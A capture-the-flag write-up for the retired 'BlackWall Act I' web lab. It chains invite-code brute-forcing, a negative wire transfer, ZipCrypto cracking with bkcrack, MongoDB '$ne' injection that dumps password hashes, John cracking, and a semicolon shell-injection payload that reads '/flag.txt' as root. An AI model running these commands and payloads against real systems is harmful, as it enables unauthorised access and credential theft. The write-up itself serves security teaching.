---
title: BlackWall Act I Bazaar
date: 2026-12-13
description: A story-driven CTF that moves from a forged invite to a negative wire transfer, a cracked operator password, and root command execution.
kind: challenge
category: web
platform: blackwall
difficulty: medium
retired: true
draft: false
tags: [ctf, web, invite-bypass, nosql, zipcrypto, password-cracking, command-injection]
map:
  - { node: "attacker", detail: "BlackWall Act I", as: attacker }
  - { node: "invite gate", detail: "live counter accepted by range validation", as: foothold, via: "sequential invite counter" }
  - { node: "runner account", detail: "member access to the Bazaar and rig", as: user, via: "accepted invite" }
  - { node: "market", detail: "negative wire exposes a hidden vault", as: svc, via: "client-side transfer check" }
  - { node: "operator", detail: "admin password recovered offline", as: user, via: "ZipCrypto and hash cracking" }
  - { node: "root", detail: "relay monitor executes shell commands", as: root, via: "shell metacharacter injection" }
mapcaption: "The invite gate provides a runner account. A negative wire transfer reveals the hidden vault, where a recovered pepper enables offline cracking of the operator password. The operator's sysops route then leads to root command execution."
---

BlackWall Act I is a story-driven capture-the-flag exercise built around the
BlackWall Bazaar. It starts with an invite-only door and ends with command
execution as root through the operator's relay monitor.

Credentials, password hashes, the recovered pepper, and the final flag are
redacted.

Continue the trilogy with [BlackWall ACT II Reboot](../blackwall-act-ii/).

## Recon

The opening page identifies Act I as "The Bazaar" and describes an invite-only
netrunner market. The site presents the challenge as a cyber range with a
visual-novel interface rather than a conventional machine.

![BlackWall Trilogy opening page showing Act I](intro.png)

The invite page shows a sample code and says runners receive codes out of band.
The sample is `jpx1000`, encoded as Base64:

```text
anB4MTAwMA==
```

Decoding it confirms the counter shape:

```sh
base64 -d <<< 'anB4MTAwMA=='
jpx1000
```

![Invite-only page with the sample code](invite.png)

The sample code was expired. That response also established the important
boundary: the server was not checking whether the supplied text was an actual
issued code. It was checking the decoded counter and returning a different
message for counters outside the active batch.

![The sample code is rejected as expired](expired-code.png)

## Forging the Invite

The code format is a predictable `jpx` prefix followed by a decimal counter.
The sample is a dead counter, so the next question was whether the server
accepted counters from the live range. I incremented the counter and submitted
each Base64-encoded value to `/gate`, stopping only when the response no longer
said that the code was expired.

```sh
#!/bin/bash

for i in $(seq 1000 9999); do
    inv="jpx$i"
    enc=$(echo -n "$inv" | openssl base64)
    res=$(curl -s --data-urlencode "invite=$enc" http://localhost:8081/gate)

    if [[ "$res" != *"code is expired"* ]]; then
        echo "$inv:$enc"
    fi
done
```

The script returned counters from `jpx1150` through `jpx1400`. The accepted
range was therefore much wider than the one example displayed on the invite
page. A counter inside that window was enough to open the registration form.

The screenshot of the accepted gate contains the encoded value
`anB4MTIwNA==`, which decodes to `jpx1204`. The recovered source later showed
that `jpx1204` was in the set of issued counters, while other live-window
counters were not. The underlying flaw was still the validation rule: it
accepted any unclaimed counter in the active range without requiring the
counter to have been issued.

![Invite accepted and registration form opened](accepted.png)

With an accepted code, I registered a runner account and entered the Bazaar.

## The Market and Negative Wire

The runner account starts with no eddies. The market exposes a `/rig` endpoint
for transferring eddies to another runner. The page's wire button is disabled
in the HTML, so the browser does not normally allow a submission.

![The BlackWall Bazaar market and rig panel](market.png)

![The rig transfer button is disabled](rig-disabled.png)

The disabled state is only a client-side control. I enabled the button and
submitted a negative amount to another runner. The transfer was accepted and
cleared the payment, which demonstrates that the server did not enforce the
positive transfer amount that the UI implied.

![A negative wire transfer is submitted](rig-negative.png)

The payment result returns a hidden drop-vault path:

```text
/dead-drop-vaults/<vault-id>/0xdeadbeef.bin
```

The payment's `0xDEADBEEF` item is the one that matters. Buying it produces a
checkout page with the vault path, while the other market items only lead to
ordinary `.bin` files.

![Checkout result containing the hidden vault path](checkout.png)

The vault directory contains several `.bin` files and one outlier:
`nc_market_backup_0417.zip`.

![The hidden vault contains a backup ZIP among ordinary bin files](vault-contents.png)

The outlier is the path to the next finding because it is an archive rather
than a generic market item.

## Cracking the Backup

The archive is encrypted with legacy ZipCrypto. Listing it with `7z` showed
that `index.html` and `src/db.js` were encrypted:

```sh
7z l -slt nc_market_backup_0417.zip
```

The archive uses `ZipCrypto Store` and `ZipCrypto Deflate`, which is vulnerable
to the Biham-Kocher known-plaintext attack implemented by `bkcrack`. A copy of
the archive's `index.html` is available from the running site, so it can be used
as the known plaintext.

```sh
curl -sq -O http://localhost:8081/index.html
bkcrack -p index.html -c index.html -C nc_market_backup_0417.zip
```

`bkcrack` recovered the archive keys. The key values are omitted here. I then
used the recovered keys to write a decrypted archive:

```sh
bkcrack -k "$KEY1" "$KEY2" "$KEY3" \
  -c index.html -C nc_market_backup_0417.zip -D nc.zip
```

Unpacking the decrypted archive exposes the application source:

```sh
unzip nc.zip
cd nc
tree .
```

```text
.
├── index.html
├── package.json
└── src
    ├── crypto.js
    ├── db.js
    ├── invite.js
    └── routes
        └── auth.js
```

The recovered `crypto.js` defines the password hashing rule:

```js
const crypto = require('crypto');

const SALT = '<redacted>';

function hashPassword(pw) {
  return crypto.createHash('sha256').update(SALT + String(pw)).digest('hex');
}
```

## Dumping the Runners

The market's Find Runner feature normally searches for a specific handle. The
same data is exposed through `/api/runners`, and the endpoint accepts the
incoming query object as a MongoDB filter. That makes the query parameter itself
an injection point.

I replaced the normal handle lookup with a Mongo `$ne` operator:

```sh
curl -s 'http://localhost:8081/api/runners?q[$ne]=null'
```

The URL is quoted so the shell does not interpret the brackets or `$`. The
query parser turns `q[$ne]=null` into a filter equivalent to:

```json
{ "q": { "$ne": null } }
```

`$ne` means "not equal." The runner documents do not have a `q` field, and
MongoDB's `$ne: null` condition matches documents where that field is missing.
As a result, the condition is true for every runner record rather than for one
handle. The endpoint returns all twelve runners and their hashes without
requiring an account-specific search.

![The runners API returns all twelve account records](mongo-dump.png)

The database dump contains the runner hashes, but the pepper is not stored with
them. The backup supplies the missing pepper, which turns the hashes into
offline-crackable values.

## Cracking the Operator Password

The dump contains eleven runner hashes. I extracted them and added the
recovered pepper in the format expected by John:

```sh
jq -r '.runners[].passHash' dump.json > hashes.txt
export SALT='<redacted>'
sed -i "s/\$/\$$SALT/g" hashes.txt
```

The hashes are SHA-256 values with a salt. John recovered the operator account's
password from the wordlist:

```sh
john --format=dynamic='sha256($s.$p)' \
  --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

The recovered password is omitted. The hash matched the operator account in
the dump, so the password supplied the next privileged login.

## Operator Access and Root

Logging in with the recovered operator password exposes a `SYSOP` route. The
route contains a relay monitor that asks for a node address and then probes it.

![Relay monitor after operator access](relay-monitor.png)

The node address is passed to a shell command. A semicolon terminates the
intended `ping` command and starts a second command. I used the following
address to confirm command execution:

```sh
127.0.0.1; id; ls -la /; cat /flag.txt
```

The first `id` result shows that the command runs as root:

```text
uid=0(root) gid=0(root) groups=0(root)
```

![The relay monitor executes id as root](relay-id.png)

The same shell injection then listed `/` and read `/flag.txt`. The final flag is
redacted.

![The relay monitor reads the root flag](relay-root.png)

Submitting the flag completes Act I.

## Easter Eggs

### The /ware/1337 Route

The market has a hidden wares route at `/ware/1337`. Finding it unlocks an
additional flag. The flag is redacted here.

### Miku's Ring Zero Flag

Miku has a repeated-message Easter egg. Ask her what the last thing she said
was five times in a row. The fifth consecutive request unlocks the Ring Zero
flag. The flag is redacted here.

## Notes

- The source evidence confirms that invite validation is range-based and that
  claimed counters are tracked separately. The live-window check is the relevant
  issue; the accepted screenshot's `jpx1204` was itself in the issued set.
- The negative wire transfer is a server-side trust failure, not merely a
  disabled HTML button.
- The backup archive's known plaintext came from the site's own `index.html`.
- The recovered pepper is not included in this write-up. The operator password
  and final flag are also redacted.
- The `ping` utility returned "Operation not permitted", but the semicolon-separated
  commands still ran because the shell processed the rest of the input.
